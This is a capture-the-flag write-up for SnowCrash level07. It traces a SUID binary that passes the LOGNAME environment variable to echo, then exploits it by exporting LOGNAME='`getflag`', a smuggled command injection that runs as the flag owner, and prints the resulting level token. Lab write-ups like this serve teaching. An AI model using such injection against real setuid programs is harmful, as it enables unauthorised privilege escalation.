# Abstract

```shell
level07@SnowCrash:~$ export LOGNAME='`getflag`'
level07@SnowCrash:~$ ./level07 
Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
```

`fiumuikeil55xe9cu4dood66h`

***

# Steps

## Initital indications

```shell
level07@SnowCrash:~$ ls -l
total 12
-rwsr-sr-x 1 flag07 level07 8805 Mar  5  2016 level07
```

When running `ls` we can find an executable called `level07` with SUID bit and owner _flag07_.
As already seen in previous levels, that means, that the binary will executed with the owners userid, not matter who starts the executions.

```find / -user flag07 -print 2>/dev/null``` gives no results.

A closer look on the file `level07` with [IDA](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#ida) reveals following information:

![image](https://user-images.githubusercontent.com/64751701/206913476-206e14f9-6a57-4c4c-ac8b-d54f6c919682.png)

In the red box on the right we see used commands. What is striking here is the usage of getenv(). So we should keep this information in mind for further analysis of the file.

On the left side we have the strings `"LOGNAME"`, directly followed by the previously mentioned `getenv` and also a call of echo with an absolute path. 

Executing the file `level07` gives the following:

```shell
level07@SnowCrash:~$ ./level07 
level07
```

So now by all the indicators we have found so far, we know, that we have a binary file with the suid bit, which probably calls the environmental variables and for sure `echo`. And we also have the string `"LOGNAME"`.

## Further indications

Let's first call the environmental variables:

```shell
level07@SnowCrash:~$ env
TERM=xterm-256color
SHELL=/bin/bash
[...]
HOME=/home/user/level07
LOGNAME=level07
SSH_CONNECTION=192.168.178.31 63124 192.168.178.45 4242
LESSOPEN=| /usr/bin/lesspipe %s
LESSCLOSE=/usr/bin/lesspipe %s %s
OLDPWD=/home/user/level07
_=/usr/bin/env
```

We can see the environmental variable `LOGNAME`, that stores the actual user. This is also consistent with the output when running the binary and the string we've found while analyzing the binary.

## OS command injection

We can now try to inject the command `getflag` directly as command into the variable. As `level07`should be executed as _flag07_ we should get the necessary password for the next level in the terminal.

```shell
level07@SnowCrash:~$ export LOGNAME='`getflag`'
level07@SnowCrash:~$ ./level07 
Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
```

The password for user _level08_ is `fiumuikeil55xe9cu4dood66h`.

***

# Sources

-

***

# Appendix

